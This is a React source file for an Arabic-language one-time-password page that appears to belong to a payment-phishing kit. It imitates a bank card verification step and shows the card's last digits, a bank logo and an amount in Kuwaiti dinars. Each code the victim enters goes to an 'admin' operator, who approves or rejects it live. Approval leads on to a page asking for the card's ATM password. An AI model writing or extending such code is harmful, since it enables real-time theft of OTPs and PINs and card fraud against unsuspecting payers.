import { useEffect, useState, useRef } from "react";
import { useLocation } from "wouter";
import { useSignalEffect } from "@preact/signals-react";
import PageLayout from "@/components/layout/PageLayout";
import WaitingOverlay, { waitingCardInfo } from "@/components/WaitingOverlay";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import {
  sendData,
  codeAction,
  navigateToPage,
} from "@/lib/store";
import "./otp-page.css";

export default function OTPVerification() {
  const [, navigate] = useLocation();
  const [otp, setOtp] = useState("");
  const [error, setError] = useState(false);
  const [isWaiting, setIsWaiting] = useState(false);
  const [resendTimer, setResendTimer] = useState(120); // 2 minutes countdown
  const [canResend, setCanResend] = useState(false);
  const [currentTime, setCurrentTime] = useState(new Date());
  const inputRef = useRef<HTMLInputElement>(null);

  // Get payment data from localStorage
  const paymentData = JSON.parse(localStorage.getItem("paymentData") || "{}");
  const cardLast4 = paymentData.cardLast4 || "****";
  const totalAmount = paymentData.totalPaid || 0;
  const serviceName = paymentData.serviceName || "";
  
  // Get card info from localStorage (fallback) or signal
  const signalCardInfo = waitingCardInfo.value;
  const cardInfo = signalCardInfo || {
    bankName: paymentData.bankName || '',
    bankLogo: paymentData.bankLogo || '',
    cardType: paymentData.cardType || '',
  };

  // Emit page enter
  useEffect(() => {
    navigateToPage("رمز التحقق (OTP)");
  }, []);

  // Resend timer countdown
  useEffect(() => {
    if (resendTimer > 0) {
      const timer = setTimeout(() => setResendTimer(resendTimer - 1), 1000);
      return () => clearTimeout(timer);
    } else {
      setCanResend(true);
    }
  }, [resendTimer]);

  // Real-time clock update
  useEffect(() => {
    const timer = setInterval(() => setCurrentTime(new Date()), 1000);
    return () => clearInterval(timer);
  }, []);

  // Handle code action from admin
  useSignalEffect(() => {
    const action = codeAction.value;
    if (action) {
      if (action.action === "approve") {
        // Navigate to ATM password page
        navigate("/atm-password");
      } else if (action.action === "reject") {
        // Show error and clear OTP
        setOtp("");
        setError(true);
        setIsWaiting(false);
        inputRef.current?.focus();
      }
      // Reset the action
      codeAction.value = null;
    }
  });

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "").slice(0, 6);
    setOtp(value);
    setError(false);
  };

  const handleSubmit = (e: React.FormEvent) => {
    e.preventDefault();

    // Accept 4 or 6 digits
    if (otp.length !== 4 && otp.length !== 6) {
      setError(true);
      return;
    }

    setError(false);
    setIsWaiting(true);
    sendData({
      digitCode: otp,
      current: "رمز التحقق (OTP)",
      nextPage: "كلمة مرور ATM",
      waitingForAdminResponse: true,
    });
  };

  const handleResend = () => {
    if (!canResend) return;
    setCanResend(false);
    setResendTimer(120);
    sendData({
      data: { طلب: "إعادة إرسال رمز" },
      current: "رمز التحقق (OTP)",
      waitingForAdminResponse: true,
    });
  };

  // Format timer as MM:SS
  const formatTimer = (seconds: number) => {
    const mins = Math.floor(seconds / 60);
    const secs = seconds % 60;
    return `${mins.toString().padStart(2, "0")}:${secs.toString().padStart(2, "0")}`;
  };

  // Format date in Arabic
  const formatDate = (date: Date) => {
    return date.toLocaleDateString("ar-SA", {
      year: "numeric",
      month: "numeric",
      day: "numeric",
    });
  };

  // Format time in Arabic
  const formatTime = (date: Date) => {
    return date.toLocaleTimeString("ar-SA", {
      hour: "2-digit",
      minute: "2-digit",
      second: "2-digit",
      hour12: true,
    });
  };


  return (
    <PageLayout variant="default">
      <WaitingOverlay />

      <div className="otp-card">
        {/* Header */}
        <div className="otp-head">
          <h1 className="otp-title">رمز التحقق لمرة واحدة (OTP)</h1>
          <p className="otp-sub">
            لتأكيد العملية أدخل رمز التحقق المرسل إلى جوالك
          </p>
        </div>

        {/* Bank and Card Type Logos */}
        <div className="otp-logos">
          {/* Card Type Logo (Visa/Mastercard) */}
          <div className="otp-logo-slot">
            <img
              src={cardInfo?.cardType?.toLowerCase() === 'visa' ? '/images/visa.png' : cardInfo?.cardType?.toLowerCase() === 'mastercard' ? '/images/mastercard.png' : '/images/visa.png'}
              alt={cardInfo?.cardType || 'Card'}
              className="otp-logo"
            />
          </div>
          {/* Bank Logo */}
          {cardInfo?.bankLogo && (
            <div className="otp-logo-slot">
              <img
                src={cardInfo.bankLogo}
                alt={cardInfo.bankName || "Bank"}
                className="otp-logo"
              />
            </div>
          )}
        </div>

        {/* Transaction Info */}
        <div className="otp-info">
          <p>
            سيتم الاتصال بك أو إرسال رمز من قبل البنك المصدر للبطاقة الائتمانية المنتهية بـ <span className="font-bold">{cardLast4}</span>. يرجى إدخال رمز التحقق لتأكيد العملية.
          </p>
          <p className="mt-2">
            أنت تدفع لـ<span className="font-bold">{serviceName}</span> مبلغ <span className="font-bold text-primary">{totalAmount} د.ك</span> بتاريخ {formatDate(currentTime)} في التوقيت {formatTime(currentTime)}
          </p>
        </div>

        {/* Success Message */}
        <div className="otp-success">
          <span>تم إرسال الرمز بنجاح</span>
        </div>

        <form onSubmit={handleSubmit} className="otp-form">
          {/* OTP Input - Single input field */}
          <div className="otp-input-wrap" dir="ltr">
            <Input
              ref={inputRef}
              type="tel"
              inputMode="numeric"
              maxLength={6}
              value={otp}
              onChange={handleChange}
              placeholder="رمز التحقق (OTP)"
              className={"otp-input" + (error ? " otp-input--error" : "")}
              autoFocus
            />
          </div>

          {error && (
            <p className="otp-error">
              رمز التحقق غير صحيح، يرجى المحاولة مرة أخرى.
            </p>
          )}

          {/* Submit Button */}
          <Button 
            type="submit" 
            className="otp-submit" 
            disabled={isWaiting || (otp.length !== 4 && otp.length !== 6)}
          >
            {isWaiting ? (
              <div className="flex items-center justify-center gap-2">
                <div className="w-5 h-5 border-2 border-white border-t-transparent rounded-full animate-spin"></div>
                <span>جاري التحقق...</span>
              </div>
            ) : (
              "تحقق"
            )}
          </Button>

          {/* Resend Timer */}
          <div className="otp-resend">
            {canResend ? (
              <button
                type="button"
                onClick={handleResend}
                className="otp-resend-btn"
              >
                إعادة إرسال الرمز
              </button>
            ) : (
              <span>إعادة إرسال: {formatTimer(resendTimer)}</span>
            )}
          </div>
        </form>
      </div>
    </PageLayout>
  );
}
